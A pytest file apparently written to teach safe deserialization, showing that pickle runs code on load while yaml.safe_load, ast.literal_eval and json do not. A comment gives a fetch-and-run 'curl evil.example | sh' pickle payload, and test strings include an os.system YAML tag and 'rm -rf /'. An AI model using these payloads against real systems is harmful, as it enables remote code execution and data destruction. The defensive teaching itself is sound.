import ast
import json
import pickle

import pytest
import yaml


class Exploit:
    """What an attacker builds. __reduce__ tells pickle what to CALL when loading."""
    def __reduce__(self):
        return (print, ("arbitrary code ran during pickle.loads",))
        # a real attacker returns (os.system, ("curl evil.example | sh",))


def test_pickle_runs_code_on_load(capsys):
    payload = pickle.dumps(Exploit())
    pickle.loads(payload)                          # NEVER do this with untrusted bytes
    assert "arbitrary code ran" in capsys.readouterr().out


def test_yaml_safe_load_refuses_python_objects():
    doc = "!!python/object/apply:os.system ['echo pwned']"
    with pytest.raises(yaml.constructor.ConstructorError):
        yaml.safe_load(doc)
    assert yaml.safe_load("price: 25\ntags: [a, b]") == {"price": 25, "tags": ["a", "b"]}


def test_literal_eval_instead_of_eval():
    assert ast.literal_eval("[1, 2, {'a': 3}]") == [1, 2, {"a": 3}]
    with pytest.raises(ValueError):
        ast.literal_eval("__import__('os').system('echo pwned')")


def test_json_is_data_only():
    assert json.loads('{"__class__": "os.system", "cmd": "rm -rf /"}') == \
        {"__class__": "os.system", "cmd": "rm -rf /"}          # just a dict, nothing runs
